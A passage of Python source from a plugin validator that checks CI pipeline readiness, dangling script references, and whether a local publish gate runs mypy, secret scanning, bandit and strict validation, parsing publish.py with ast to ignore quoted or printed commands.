    # Patterns to skip in path validation (common false positives)
    skip_patterns = {
        "node_modules/",
        "__pycache__/",
        ".git/",
        "<placeholder",
        "${",
        "$(",
    }

    # Shared URL cache across all files (avoid re-checking same URL)
    url_cache: dict[str, bool] = {}

    # Reference files (skills/*/references/*.md) are documentation about the USER's
    # plugin, not about this plugin. Backtick paths in those files describe the target
    # plugin structure, so they should not be validated as references to files in THIS
    # plugin. We pass a flag to downgrade plugin-internal backtick path errors to
    # WARNING in reference files.
    # Issue #180: the dead-link phase is the loop, not any one call — each file
    # gets its own per-host semaphores, so nothing paces the whole sweep. One
    # deadline spans every file so the phase can never approach the CI job's own
    # timeout-minutes, no matter how many files or how slow the hosts are.
    url_deadline = time.monotonic() + url_check_phase_timeout()
    url_skipped: list[str] = []

    for md_file in sorted(md_files):
        # Reference files and command files describe the USER's plugin structure,
        # not this plugin. Backtick paths there are documentation examples.
        is_reference_doc = "/references/" in str(md_file) or "/commands/" in str(md_file)
        # Validate file path references
        validate_md_file_paths(
            md_file, plugin_root, report, skip_patterns=skip_patterns, is_reference_doc=is_reference_doc
        )
        # Validate URLs
        validate_md_urls(
            md_file, plugin_root, report, url_cache=url_cache,
            deadline=url_deadline, skipped=url_skipped,
        )

    if url_skipped:
        # ONE finding for the whole phase, not one per URL — a budget overrun is
        # a single fact about the run. WARNING so it can never block a gate: an
        # unchecked link must not fail a plugin that may well have none broken.
        report.warning(
            f"Dead-link check budget ({url_check_phase_timeout():g}s) exhausted — "
            f"{len(url_skipped)} URL(s) were NOT checked, so they are neither "
            f"confirmed alive nor reported dead. Raise "
            f"PLUGIN_URL_CHECK_PHASE_TIMEOUT, or set CPV_SKIP_URL_CHECK=1 if this "
            f"environment cannot reach the network. First skipped: "
            f"{', '.join(url_skipped[:3])}",
            "markdown URLs",
        )


def validate_pipeline_readiness(plugin_root: Path, report: ValidationReport) -> None:
    """Check that the plugin has CI/CD pipeline infrastructure.

    Profile-aware (TRDD-e9f13df1, issue #130): a ``remote-validation`` plugin
    intentionally ships NO vendored CPV validator scripts — validation is the
    remote ``cpv-remote-validate --strict`` gate, run identically in publish.py,
    the hooks, and CI. CPV recognizes this shape so the readiness output
    documents it (an INFO line) rather than treating the deliberate absence of
    vendored validators as a gap. The actually-recommended pipeline files
    (publish.py, cliff.toml, the notify workflow) are still checked normally —
    a remote-validation plugin HAS those; recognizing the profile is
    informative, never suppressive.
    """
    # Pipeline profile (informative; never relaxes a check below). Resolution
    # fails SAFE to `standard` on any error.
    try:
        from cpv_pipeline_profile import PROFILE_STANDARD, resolve_pipeline_profile

        profile = resolve_pipeline_profile(plugin_root)
    except Exception:  # noqa: BLE001 — advisory; any failure falls back to `standard` (unchanged behavior)
        profile = "standard"
        PROFILE_STANDARD = "standard"  # noqa: N806 — local fallback constant when the import failed
    if profile != PROFILE_STANDARD:
        report.info(
            f"Detected `{profile}` pipeline profile — CPV judges this plugin's "
            f"cpv-canonical-pipeline files against the {profile} canon (e.g. a "
            f"remote-validation plugin's intentionally-absent vendored "
            f"validators are not a gap; its remote `cpv-remote-validate` gate "
            f"is the validation path). The shared canon (SHA-pins, "
            f"least-privilege permissions, notify chain, version consistency, "
            f"atomic push) is still fully enforced."
        )

    # binary-release STRUCTURAL recognition (#115 / Piece C2a). A binary-release
    # plugin's release workflow is toolchain-specific and can NEVER byte-match
    # the standard `release.yml`, so reporting it as a "missing standard
    # release.yml" gap is a false flag. Recognize it STRUCTURALLY instead: a
    # CANONICAL binary-release workflow (SHA-pinned third-party actions +
    # least-privilege split + a checksum step + a build matrix) is documented as
    # the recognized canon (INFO, not a gap); a DEFICIENT one (missing any of
    # the four) WARNs, naming the missing requirement(s). SELECTOR not
    # SUPPRESSOR (TRDD-02e1672b) — declaring binary-release HOLDS the plugin to
    # the binary-release canon; a deficient workflow is never silenced. Fails
    # SAFE (skips, no false claim) on any error.
    if profile == "binary-release":
        try:
            from cpv_pipeline_profile import (
                binary_release_canonical_status,
                binary_release_release_workflow,
            )

            br_wf = binary_release_release_workflow(plugin_root)
            if br_wf is not None:
                br_canonical, br_missing = binary_release_canonical_status(plugin_root)
                try:
                    br_rel = str(br_wf.relative_to(plugin_root))
                except ValueError:
                    br_rel = br_wf.name
                if br_canonical:
                    report.info(
                        f"Recognized `{br_rel}` as a CANONICAL binary-release "
                        f"release workflow (SHA-pinned third-party actions, a "
                        f"least-privilege permissions split, a checksum step, "
                        f"and a build matrix over targets — the janitor "
                        f"`memgrep-release.yml` shape). This is NOT a 'missing "
                        f"standard release.yml' gap: a binary-release workflow "
                        f"is toolchain-specific and is judged structurally, not "
                        f"by byte-matching the standard template."
                    )
                else:
                    report.warning(
                        f"`{br_rel}` is this plugin's binary-release workflow "
                        f"but is NOT yet a CANONICAL binary-release release "
                        f"workflow — it is missing: {', '.join(br_missing)}. A "
                        f"binary-release workflow is judged structurally (it "
                        f"cannot byte-match the standard `release.yml`); add the "
                        f"missing requirement(s) above. Advisory and "
                        f"non-blocking; the `binary-release` profile is a "
                        f"SELECTOR not a suppressor (TRDD-02e1672b)."
                    )
        except Exception:  # noqa: BLE001 — recognition is advisory; any failure skips it (no false claim either way)
            pass

    # Pre-push hook
    hook_paths = [
        plugin_root / ".githooks" / "pre-push",
        plugin_root / "git-hooks" / "pre-push",
    ]
    if any(p.exists() for p in hook_paths):
        report.passed("Pre-push hook found")
    else:
        report.minor(
            "No pre-push hook found (.githooks/pre-push or git-hooks/pre-push) — recommended for quality gates"
        )

    # Publish script — also the gate for the two plugin<->marketplace README
    # chain checks below: a plugin with no publish pipeline at all has no
    # release step to wire a dispatch or a badge into, so nagging it about
    # either would be noise (issue: "half-built chain" gate).
    has_publish_pipeline = (plugin_root / "scripts" / "publish.py").exists()
    if has_publish_pipeline:
        report.passed("scripts/publish.py found")
    else:
        report.warning("No scripts/publish.py found — recommended for release automation")

    # Changelog config
    if (plugin_root / "cliff.toml").exists():
        report.passed("cliff.toml found (git-cliff changelog)")
    else:
        report.warning("No cliff.toml found — recommended for automated changelog generation")

    # GitHub workflows
    workflows_dir = plugin_root / ".github" / "workflows"
    if workflows_dir.is_dir() and list(workflows_dir.glob("*.yml")):
        report.passed("GitHub workflows found")
    else:
        report.minor("No .github/workflows/*.yml found — recommended for CI/CD automation")

    # Marketplace notification workflow (filename-existence — kept as-is,
    # unchanged from the pre-existing check: a plausibly-named workflow file
    # is a coarse but useful structural signal on its own).
    if workflows_dir.is_dir():
        notify_names = ["notify-marketplace.yml", "notify.yml", "marketplace-notify.yml"]
        if any((workflows_dir / n).exists() for n in notify_names):
            report.passed("Marketplace notification workflow found")
        else:
            report.warning("No notify-marketplace.yml workflow — plugin updates won't auto-notify marketplaces")

    # Marketplace notification CONTENT verification (extends the check
    # above): a filename match alone does not prove the workflow actually
    # DISPATCHES — a stub or half-migrated `notify-marketplace.yml` with no
    # `repository_dispatch` step is functionally identical to having no
    # notify workflow at all, and the filename check above would pass it
    # silently. Scoped to plugins with a publish pipeline (`has_publish_pipeline`):
    # a plugin with no release automation at all has no release step to wire
    # a dispatch into, so warning here would be pure noise.
    #
    # A plugin repo cannot see its marketplace's own configuration — a
    # marketplace MAY instead poll plugin versions on a schedule/dispatch
    # (see `sync_marketplace_versions.py`), in which case a missing notify
    # dispatch is not necessarily a defect. So this is worded as a
    # CAPABILITY GAP, never a claim that the marketplace README WILL go stale.
    if has_publish_pipeline and workflows_dir.is_dir():
        workflow_files = sorted(workflows_dir.glob("*.yml")) + sorted(workflows_dir.glob("*.yaml"))
        dispatches_plugin_updated = False
        for wf in workflow_files:
            try:
                text = wf.read_text(encoding="utf-8", errors="replace")
            except OSError:
                continue
            if "plugin-updated" in text and re.search(r"repository[-_]dispatch|/dispatches\b", text):
                dispatches_plugin_updated = True
                break
        if dispatches_plugin_updated:
            report.passed("A workflow dispatches `plugin-updated` to notify the marketplace")
        else:
            report.warning(
                "This plugin does not notify its marketplace on release "
                "(no workflow performs a `plugin-updated` repository_dispatch) "
                "— unless the marketplace polls on a schedule, its catalog "
                "entry and README table will lag behind this plugin's "
                "version. Add `.github/workflows/notify-marketplace.yml` with "
                "a `repository_dispatch` step (`event-type: plugin-updated`, "
                "e.g. via `peter-evans/repository-dispatch`) to close the gap."
            )

    # README version badge — the sibling half of the chain. publish.py's
    # canon `stage_update_badges` step rewrites a `version-X.Y.Z-blue`
    # shields.io badge on every release (see generate_plugin_repo.py's
    # `gen_publish_py`, step 12); a README with no such badge means that step
    # has nothing to update, so the plugin's own advertised version silently
    # drifts from its actual released version. Only checked when the plugin
    # HAS a publish pipeline, for the same reason as above.
    if has_publish_pipeline:
        readme_path = plugin_root / "README.md"
        has_version_badge = False
        if readme_path.exists():
            try:
                readme_text = readme_path.read_text(encoding="utf-8", errors="replace")
            except OSError:
                readme_text = ""
            has_version_badge = bool(re.search(r"version-\d+\.\d+\.\d+-blue", readme_text))
        if has_version_badge:
            report.passed("README.md has a version badge publish.py can update")
        else:
            report.warning(
                "README.md has no `version-X.Y.Z-blue` shields.io badge — "
                "publish.py's badge-update step (step 12, `stage_update_badges`) "
                "has nothing to rewrite on release, so the README's advertised "
                "version will silently drift from the actual released version. "
                "Add a badge such as "
                "`![version](https://img.shields.io/badge/version-0.1.0-blue)`."
            )


# Regex matching `scripts/<name>.py` references in workflow / hook / template
# files. Captures the script name only (no leading `scripts/` for cleaner
# error messages).
#   - The lookbehind `(?<![\w./])` blocks matches inside paths like
#     `prefix/scripts/x.py` from being conflated with the project's scripts/.
#   - The lookahead `(?![\w.])` blocks matches like `scripts/x.py.bak.gz` —
#     a trailing `.` means the `.py` is part of a longer extension chain
#     (backup, archive, .pyc-derivative), not an actual script reference.
_SCRIPT_REF_RE = re.compile(r"(?<![\w./])scripts/([A-Za-z_][A-Za-z0-9_]*\.py)(?![\w.])")


def _ref_after_comment_marker(line: str, match_start: int) -> bool:
    """True iff the match begins after an (unquoted) ``#`` comment marker on the line.

    The dangling-ref targets — ``.github/workflows/*.yml|*.yaml``, the
    ``.git/hooks/pre-push`` + ``git-hooks/*`` shell hooks, the
    cpv-plugin-validation-skill reference hook, and ``setup_plugin_pipeline.py`` —
    all use ``#`` as their comment marker (YAML, shell, Python). Everything after
    an unquoted ``#`` is never executed, so a ``scripts/*.py`` token sitting in a
    comment tail can never be a live invocation: skipping it cannot hide a real
    dangling reference (FP issue #127). A real ``run:``/invocation token before
    the ``#`` still records.

    Quote state is tracked so a ``#`` inside a quoted string is NOT treated as a
    comment marker (defensive: ``run: echo "scripts/x.py # not a comment"``).
    Script-ref paths never contain ``#``, so the marker we care about is always
    outside the matched token.
    """
    in_s = in_d = False
    for ch in line[:match_start]:
        if ch == "'" and not in_d:
            in_s = not in_s
        elif ch == '"' and not in_s:
            in_d = not in_d
        elif ch == "#" and not in_s and not in_d:
            return True
    return False


def _collect_script_refs(text: str, source_label: str) -> list[tuple[str, int, str]]:
    """Yield (script_name, line_no, line_excerpt) for every scripts/*.py
    reference found in ``text``. Used by ``validate_pipeline_script_refs``.
    """
    refs: list[tuple[str, int, str]] = []
    for line_no, line in enumerate(text.splitlines(), start=1):
        for match in _SCRIPT_REF_RE.finditer(line):
            # FP issue #127: a path inside a `#` comment is documentation, not a
            # live invocation — skip it so a comment mentioning a removed script
            # (e.g. "# Issue #11: removed local scripts/validate_plugin.py")
            # does not flag as a dangling reference. A real run: invocation on
            # the same line (before the `#`) still records.
            if _ref_after_comment_marker(line, match.start()):
                continue
            script_name = match.group(1)
            excerpt = line.strip()
            if len(excerpt) > 120:
                excerpt = excerpt[:117] + "..."
            refs.append((script_name, line_no, excerpt))
    _ = source_label  # kept for caller-side diagnostics
    return refs


def validate_pipeline_script_refs(plugin_root: Path, report: ValidationReport) -> None:
    """Detect dangling `scripts/<name>.py` references in pipeline surface area.

    Why this exists: every time a script in `scripts/` is renamed or removed,
    multiple consumers silently break — `.github/workflows/*.yml`, the locally
    installed `.git/hooks/pre-push`, the published `setup_plugin_pipeline.py`
    template, and the `cpv-plugin-validation-skill` reference hooks all hardcode
    `scripts/<name>.py` paths. The v2.65.0 lint consolidation triggered exactly
    this regression — `lint_files.py` was removed but CI + the local hook still
    invoked it, breaking every push until a follow-up patch.

    This validator scans every place a stale reference could hide and emits
    MAJOR for each missing target. Catching dangling references at PR / release
    time is the only durable fix; the alternative is rediscovering the bug
    every time a script gets renamed.
    """
    scripts_dir = plugin_root / "scripts"
    if not scripts_dir.is_dir():
        return  # plugin without a scripts/ folder — nothing to check

    # Files that may legitimately hardcode `scripts/<name>.py` paths.
    targets: list[tuple[Path, str]] = []

    # GitHub workflows.
    workflows_dir = plugin_root / ".github" / "workflows"
    if workflows_dir.is_dir():
        for wf in sorted(workflows_dir.glob("*.yml")):
            targets.append((wf, f".github/workflows/{wf.name}"))
        for wf in sorted(workflows_dir.glob("*.yaml")):
            targets.append((wf, f".github/workflows/{wf.name}"))

    # Locally-installed git hook (only present in dev checkouts; absent in
    # cache installs because .git/ isn't shipped, so this is naturally a
    # no-op for end users).
    installed_hook = plugin_root / ".git" / "hooks" / "pre-push"
    if installed_hook.is_file():
        targets.append((installed_hook, ".git/hooks/pre-push"))

    # Git-tracked source-of-truth hook templates under git-hooks/. These
    # are the canonical templates that setup_git_hooks.py copies into
    # .git/hooks/, so a stale ref here propagates to every fresh install.
    # The v2.65.0 lint_files.py-removal regression slipped through because
    # this directory was NOT scanned by the validator — the installed
    # copy under .git/hooks/ had been hand-patched, so .git/hooks/pre-push
    # passed validation while git-hooks/pre-push (the source) still had
    # the dangling reference.
    git_hooks_dir = plugin_root / "git-hooks"
    if git_hooks_dir.is_dir():
        for hook_name in (
            "pre-push",
            "pre-commit",
            "post-rewrite",
            "post-merge",
            "commit-msg",
        ):
            tracked_hook = git_hooks_dir / hook_name
            if tracked_hook.is_file():
                targets.append((tracked_hook, f"git-hooks/{hook_name}"))

    # Plugin-validation-skill reference hooks (template that gets copied into
    # plugins by setup_plugin_pipeline).
    pvs_hook = plugin_root / "skills" / "cpv-plugin-validation-skill" / "references" / "pre-push-hook.py"
    if pvs_hook.is_file():
        targets.append((pvs_hook, "skills/cpv-plugin-validation-skill/references/pre-push-hook.py"))

    # The pipeline-template generator itself — its embedded PRE_PUSH_HOOK
    # string is the source-of-truth for newly-scaffolded plugins.
    pipeline_gen = plugin_root / "scripts" / "setup_plugin_pipeline.py"
    if pipeline_gen.is_file():
        targets.append((pipeline_gen, "scripts/setup_plugin_pipeline.py"))

    if not targets:
        return

    # Build the set of scripts that actually exist on disk.
    existing_scripts = {p.name for p in scripts_dir.glob("*.py")}

    for path, label in targets:
        try:
            text = path.read_text(encoding="utf-8", errors="replace")
        except OSError:
            continue
        for script_name, line_no, excerpt in _collect_script_refs(text, label):
            if script_name in existing_scripts:
                continue
            report.major(
                f"Dangling reference to scripts/{script_name} in {label}:{line_no} — "
                f"the script does not exist. Update the reference or restore the file. "
                f"Line: {excerpt}",
                file=label,
                line=line_no,
            )


# RC-PUBLISH-GATE-PARITY-001 (issue #280). Both probes are deliberately
# comment-blind: a `# mypy` mention runs nothing, so it must not count as the
# local gate covering mypy. Same non-comment-line shape as cpv_ci_preflight's
# MYPY_WORKFLOW_RUN_PATTERN so the CI side and the local side judge alike.
_PUBLISH_MYPY_RE = re.compile(r"(?m)^[^#\n]*\bmypy\b")
# `ci-preflight` / `cpv_ci_preflight` on a non-comment line: CPV's CI-parity
# preflight itself runs the mypy gate (G2d), so delegating to it covers mypy.
_PUBLISH_CI_PREFLIGHT_RE = re.compile(r"(?m)^[^#\n]*(?:ci-preflight|cpv_ci_preflight)")
# TRDD-EC13BT9R (issue #299 B2/C1): a publish.py that reads
# `cpv.skillaudit_advisory` downgrades skillaudit-tagged CRITICAL/MAJOR findings
# to advisory and then PASSES when only those remain - the scanned plugin is
# changing a CPV rule, which the owner policy forbids. Case-insensitive and
# comment-blind on purpose: the mention itself is the evidence.
_PUBLISH_SKILLAUDIT_ADVISORY_RE = re.compile(r"skillaudit_advisory", re.IGNORECASE)


def validate_publish_gate_parity(plugin_root: Path, report: ValidationReport) -> None:
    """BLOCK a local publish gate that skips a mypy check CI enforces (RC-PUBLISH-GATE-PARITY-001).

    Why this exists (issue #280): a plugin's release.yml ran
    ``uv run mypy scripts/ --ignore-missing-imports`` but its local
    ``scripts/publish.py`` gate never ran mypy, so publish.py pushed a tag
    carrying a type error and the Release run failed AFTER the tag was public.
    The plugin listed ``scripts/publish.py`` under
    ``cpv.pipeline.intentional_divergence``, which demoted CPV's drift finding
    (RC-PIPELINE-DRIFT-001) to INFO — nothing said the local gate skips a check
    CI enforces.

    This check is deliberately independent of ``intentional_divergence``: a
    declared divergence must not hide a gate gap, so the key is never read here.
    """
    publish = plugin_root / "scripts" / "publish.py"
    if not publish.is_file():
        return
    try:
        text = publish.read_text(encoding="utf-8", errors="replace")
    except OSError:
        return
    # TRDD-EC13BT9R (issue #299 B2/C1): a SECOND, independent check, run before
    # the mypy probe's early returns. A publish.py that reads
    # `cpv.skillaudit_advisory` downgrades skillaudit-tagged CRITICAL/MAJOR
    # findings to advisory and PASSES when only those remain, and the manifest
    # may also declare the key - CPV rules cannot be changed by the scanned
    # plugin (owner policy). Like the mypy probe, this applies even when
    # publish.py is listed in cpv.pipeline.intentional_divergence.
    if "skillaudit_advisory" in load_cpv_config(plugin_root) or _PUBLISH_SKILLAUDIT_ADVISORY_RE.search(text):
        report.major(
            "[RC-PUBLISH-SKILLAUDIT-DOWNGRADE-001] scripts/publish.py downgrades "
            "skillaudit-tagged CRITICAL/MAJOR findings to advisory via cpv.skillaudit_advisory, "
            "so CPV findings stop blocking the publish. CPV rules cannot be changed by the "
            "scanned plugin (owner policy); remove the opt-in and fix the findings instead.",
            file="scripts/publish.py",
        )
    # Issue #299 C2: a THIRD independent check, also before the mypy early returns and
    # also blind to intentional_divergence: one MAJOR per canon security gate the local
    # publish gate does not run (stricter; owner severity ruling pending, census in the
    # Lane C batch 1 report).
    for gate in _publish_security_gate_gaps(plugin_root, text):
        report.major(
            f"[RC-PUBLISH-SECURITY-GATE-001] scripts/publish.py does not run the canon security gate: "
            f"{gate}. A divergent publish gate must still run every canon security gate (or say "
            "which one it replaces); this check applies even when publish.py is declared in "
            "cpv.pipeline.intentional_divergence.",
            file="scripts/publish.py",
        )
    try:
        from cpv_ci_preflight import _mypy_workflow_wired
    except ImportError:
        return
    if not _mypy_workflow_wired(plugin_root):
        return
    if _PUBLISH_MYPY_RE.search(text) or _PUBLISH_CI_PREFLIGHT_RE.search(text):
        return
    report.major(
        "[RC-PUBLISH-GATE-PARITY-001] scripts/publish.py never runs mypy, but a CI workflow does "
        "(Release/Lint type check). A type error passes the local publish gate, the tag is pushed, "
        "and the CI run fails after the tag is public (issue #280). Add a mypy step to the local "
        "gate (canonical gate G2d: `uv run mypy scripts/ --ignore-missing-imports`), or run "
        "`cpv-remote-validate ci-preflight .` from publish.py. This check applies even when "
        "publish.py is declared in cpv.pipeline.intentional_divergence.",
        file="scripts/publish.py",
    )


# RC-PUBLISH-SECURITY-GATE-001 (issue #299 C2). Probes of the canon security gates in
# COMMAND context only, on non-comment lines: a quoted argv element / shutil.which name,
# or a shell form with a subcommand. A prose mention (a print string, a docstring
# "Secret scan (trufflehog)") does not count. Every canon profile publish.py (standard,
# remote-validation, submodule-build, binary-release) and the canon pre-push satisfy them.
_PUBLISH_SECRET_SCAN_RE = re.compile(
    r"(?m)^[^#\n]*(?:[\"\x27](?:trufflehog|gitleaks)[\"\x27]"
    r"|\btrufflehog\s+(?:git|filesystem|github|gitlab|s3|gcs|docker)\b"
    r"|\bgitleaks\s+(?:detect|protect|git|dir|stdin)\b)"
)
# A CPV validator invocation (quoted argv element, shell `... plugin`, or the script
# path) with a quoted or shell --strict on that line or the next three (the canon
# splits the argv list over lines). A --strict further away (`mypy --strict`) does not count.
# Lane C review C2 (DoS): the line prefix `^[^#\n]*` before the mention was greedy and
# backtracked to every mention on the line, then scanned the tail again: quadratic (152 KB of
# `validate_plugin.py ` took 24 s through _publish_code_text). The atomic group commits to the
# FIRST mention of the line, so the search is linear. The match set is the old one or a SUBSET
# (stricter, the gate is reported missing): the only loss is a later mention on the same line
# whose `\s+plugin` crosses a newline and so moves the 3-line window one line down, e.g.
# `"cpv-validate" cpv-validate` / `plugin` / 2 lines / ` --strict` (pinned by
# tests/test_lane_c_c2_regex_linear.py).
_PUBLISH_CPV_STRICT_RE = re.compile(
    r"(?m)^(?>[^#\n]*?(?:[\"\x27](?:cpv-remote-validate|cpv-validate)[\"\x27]"
    r"|\b(?:cpv-remote-validate|cpv-validate)\s+plugin\b|(?:remote_validation|validate_plugin)\.py))"
    r"[^\n]*(?:\n[^\n]*){0,3}?(?:[\"\x27]--strict[\"\x27]|\s--strict\b)"
)
# bandit run as a command (quoted argv element or `bandit -...`), or delegated to CPV
# ci-preflight (quoted argv element, shell form, or an import), which runs the
# Mega-Linter-enabled scanners, bandit included.
_PUBLISH_BANDIT_RE = re.compile(
    r"(?m)^[^#\n]*(?:[\"\x27](?:bandit|ci-preflight)[\"\x27]|\bbandit\s+-"
    r"|\bcpv-remote-validate\s+ci-preflight\b|\bimport\s+cpv_ci_preflight\b"
    r"|\bfrom\s+cpv_ci_preflight\s+import\b|cpv_ci_preflight\.py)"
)

# Lane C review C5: git-hooks/pre-push text that NAMES a secret scan without running it. A
# heredoc fed to the no-op `:` (or `true`) is a comment block; an echo / printf command only
# prints. Both satisfied the secret-scan probe before. Linear on purpose (C2): one line at a
# time, no nested quantifiers.
_SHELL_NOOP_HEREDOC_RE = re.compile(r"""^\s*(?::|true)\s*<<(-?)\s*(["\x27]?)([A-Za-z_][A-Za-z0-9_]*)\2""")
_SHELL_PRINT_CMD_RE = re.compile(r"(?:^|[;&|(]|\bthen\b|\bdo\b|\belse\b)\s*(?:echo|printf)\b")


def _pre_push_code_text(text: str) -> str:
    """The pre-push hook with no-op heredoc bodies and echo/printf commands removed.

    Only REMOVES text, so it can only make the secret-scan probe stricter. A `: <<X` /
    `true <<X` line and its body up to the delimiter line are dropped (`<<-` strips leading
    tabs before the delimiter compare); an unterminated heredoc runs to the end of the file.
    On every other line, everything from the first echo/printf command (at line start or
    after `;`, `&`, `|`, `(`, then, do, else) to the end of the line is dropped, so a scan
    that runs BEFORE the echo on the same line (`trufflehog ... || echo failed`) still counts.
    Residuals (stricter): a real scan after an echo on the same line (`echo x; trufflehog
    ...`) is not read. Residuals (lenient, text that still counts without running a scan):
    a heredoc fed to another non-shell command (`cat >/dev/null <<X`), a string assignment
    (`MSG="trufflehog git ..."`), an echo after `if`, `{` or `!`, `/bin/echo` or `command
    echo`, and a shell function that is never called.
    """
    out: list[str] = []
    lines = text.splitlines()
    i = 0
    while i < len(lines):
        heredoc = _SHELL_NOOP_HEREDOC_RE.match(lines[i])
        i += 1
        if heredoc:
            strip_tabs = heredoc.group(1) == "-"
            delimiter = heredoc.group(3)
            while i < len(lines):
                body = lines[i].lstrip("\t") if strip_tabs else lines[i]
                i += 1
                if body == delimiter:
                    break
            continue
        line = lines[i - 1]
        printer = _SHELL_PRINT_CMD_RE.search(line)
        out.append(line[: printer.start()] if printer else line)
    return "\n".join(out)

def _publish_security_gate_gaps(plugin_root: Path, publish_text: str) -> list[str]:
    """Names of canon security gates the local publish gate does not run (issue #299 C2).

    Independent of ``cpv.pipeline.intentional_divergence`` (never read): a divergent
    publish.py must still run each canon security gate. The secret scan may also live
    in git-hooks/pre-push (the canon runs trufflehog there on feature branches).
    Bandit is required only when .mega-linter.yml enables PYTHON_BANDIT.
    """
    # Code-only view of publish.py (issue #299 C2 hardening): docstrings and bare
    # module-level strings, which may QUOTE a gate command without running it, are dropped.
    code_text = _publish_code_text(publish_text)
    gaps: list[str] = []
    pre_push = plugin_root / "git-hooks" / "pre-push"
    pre_push_text = ""
    if pre_push.is_file():
        try:
            pre_push_text = pre_push.read_text(encoding="utf-8", errors="replace")
        except OSError:
            pre_push_text = ""
    # Lane C review C5: echo/printf text and no-op heredoc bodies of the pre-push name a scan
    # without running it, so they are removed before the probe (see _pre_push_code_text).
    if not (
        _PUBLISH_SECRET_SCAN_RE.search(code_text) or _PUBLISH_SECRET_SCAN_RE.search(_pre_push_code_text(pre_push_text))
    ):
        gaps.append("secret scan (trufflehog or gitleaks) at publish or pre-push")
    if not _PUBLISH_CPV_STRICT_RE.search(code_text):
        gaps.append("CPV strict validation (`cpv-remote-validate plugin . --strict`)")
    try:
        from cpv_ci_preflight import (  # noqa: PLC0415
            _megalinter_disabled_linters,
            _megalinter_enabled_linters,
        )

        enabled = _megalinter_enabled_linters(plugin_root) or set()
        disabled = _megalinter_disabled_linters(plugin_root)
        bandit_on = "PYTHON_BANDIT" in enabled and not ({"PYTHON_BANDIT", "PYTHON"} & disabled)
    except ImportError:
        # Fail closed: without the parser, treat bandit as enabled when a config exists.
        bandit_on = (plugin_root / ".mega-linter.yml").is_file()
    if bandit_on and not _PUBLISH_BANDIT_RE.search(code_text):
        gaps.append("bandit (enabled in .mega-linter.yml)")
    return gaps



def _publish_code_text(publish_text: str) -> str:
    """A code-only rendering of publish.py for the C2 probes (issue #299 C2 hardening).

    Parsed with ``ast`` (never imported or run). Kept, one line per node: every
    import statement; the string constants that are direct arguments / keyword values
    of a call; the string elements of every list, tuple and set literal (argv lists
    held in a variable or returned included); a string assigned to a variable, returned,
    or held as a dict value; the literal parts of an f-string. Each string is rendered
    quoted, with its own newlines kept, so a shell script string keeps one shell line per
    text line.
    Dropped: comments, docstrings and any other bare string expression statement (a
    module-level string), which can QUOTE a gate command without running it.
    Message-only positions are dropped too: the arguments of print() and of logging /
    logger calls (exact receiver names logging/logger/log, <x>.logger, <x>.log,
    getLogger(...); never a substring match), and raise / assert messages.
    Residuals (stated in the Lane C batch 1 report): a returned or dict-value string
    counts in ANY context (lenient: it may quote a command that never runs); a message
    passed to another printer (e.g. a custom cprint()) still counts; a command built by
    "a" + "b" concatenation, or held as a default argument value, is not read (stricter:
    the gate is reported missing); a gate run INSIDE a print()/log argument is not read
    (stricter). A publish.py that does not parse FAILS CLOSED (Lane C review C5): it is read
    as having no gate text, so every gap is reported. It used to fall back to the raw text,
    which a docstring quoting the gate commands satisfied; such a file cannot run any gate.
    """
    import ast  # noqa: PLC0415

    try:
        tree = ast.parse(publish_text)
    except (SyntaxError, ValueError):
        return ""

    def _q(values: list[ast.expr]) -> str:
        return ", ".join(
            "\"" + v.value + "\"" for v in values if isinstance(v, ast.Constant) and isinstance(v.value, str)
        )

    # Message-only positions (main-agent decision, Lane C batch 1 final round): the
    # arguments of print(...) and of logging/logger calls, and the message of a raise or
    # an assert, only DESCRIBE a command, so nothing under them is read. Collected first,
    # because ast.walk below visits every nested node of those subtrees too.
    log_methods = {"debug", "info", "warning", "warn", "error", "exception", "critical", "log"}

    def _is_logger_receiver(value: ast.expr) -> bool:
        # Exact logger names only (`logging`, `logger`, `log`, `_logger`, `LOGGER`, and
        # `<x>.logger` / `<x>.log`), never a substring: `catalog.error(...)` or
        # `dialog.info(...)` is not a logger, and its arguments stay code.
        if isinstance(value, ast.Name):
            return value.id.lower().lstrip("_") in {"logging", "logger", "log"}
        if isinstance(value, ast.Attribute):
            return value.attr.lower().lstrip("_") in {"logger", "log"}
        if isinstance(value, ast.Call):
            # logging.getLogger(__name__).info(...)
            return isinstance(value.func, ast.Attribute) and value.func.attr == "getLogger"
        return False
    message_only: set[int] = set()

    def _mark(subtree: ast.AST | None) -> None:
        if subtree is not None:
            message_only.update(id(n) for n in ast.walk(subtree))

    for node in ast.walk(tree):
        if isinstance(node, ast.Call):
            func = node.func
            is_print = isinstance(func, ast.Name) and func.id == "print"
            is_log = (
                isinstance(func, ast.Attribute)
                and func.attr in log_methods
                and _is_logger_receiver(func.value)
            )
            if is_print or is_log:
                message_only.add(id(node))  # the call itself renders its args below
                for arg in [*node.args, *(k.value for k in node.keywords)]:
                    _mark(arg)
        elif isinstance(node, ast.Raise):
            _mark(node.exc)
            _mark(node.cause)
        elif isinstance(node, ast.Assert):
            _mark(node.msg)

    lines: list[str] = []
    for node in ast.walk(tree):
        if id(node) in message_only:
            continue
        if isinstance(node, ast.Import):
            lines.extend(f"import {alias.name}" for alias in node.names)
        elif isinstance(node, ast.ImportFrom) and node.module:
            lines.append(f"from {node.module} import " + ", ".join(a.name for a in node.names))
        elif isinstance(node, ast.Call):
            rendered = _q([*node.args, *(k.value for k in node.keywords)])
            if rendered:
                lines.append(rendered)
        elif isinstance(node, (ast.List, ast.Tuple, ast.Set)):
            rendered = _q(list(node.elts))
            if rendered:
                lines.append(rendered)
        elif isinstance(node, (ast.Assign, ast.AnnAssign, ast.Return)) and node.value is not None:
            # A command string held in a variable (`CMD = "trufflehog git ."`) or returned
            # by a helper (`return "trufflehog git ."`) is code.
            rendered = _q([node.value])
            if rendered:
                lines.append(rendered)
        elif isinstance(node, ast.Dict):
            # A command string held as a dict value (a gate table) is code.
            rendered = _q([v for v in node.values if v is not None])
            if rendered:
                lines.append(rendered)
        elif isinstance(node, ast.JoinedStr):
            # An f-string command (`f"trufflehog git {root}"`): its literal parts, joined.
            literal = "".join(
                v.value for v in node.values if isinstance(v, ast.Constant) and isinstance(v.value, str)
            )
            if literal:
                lines.append("\"" + literal + "\"")
    # Nodes are separated by 4 empty lines so the 3-line window of _PUBLISH_CPV_STRICT_RE
    # never pairs a validator call with a --strict of an UNRELATED node (`mypy --strict`).
    return "\n\n\n\n\n".join(lines)


# ── RC-WORKFLOW-PATH-BROKEN (issue #21 ask #2) ────────────────────────────────
# Path-shape heuristic: a token is "path-like" if it starts with one of these
# prefixes or carries a trailing ".sh"/".py" extension. We DELIBERATELY keep
# this list narrow — broadening it (e.g. matching every `*` or every relative
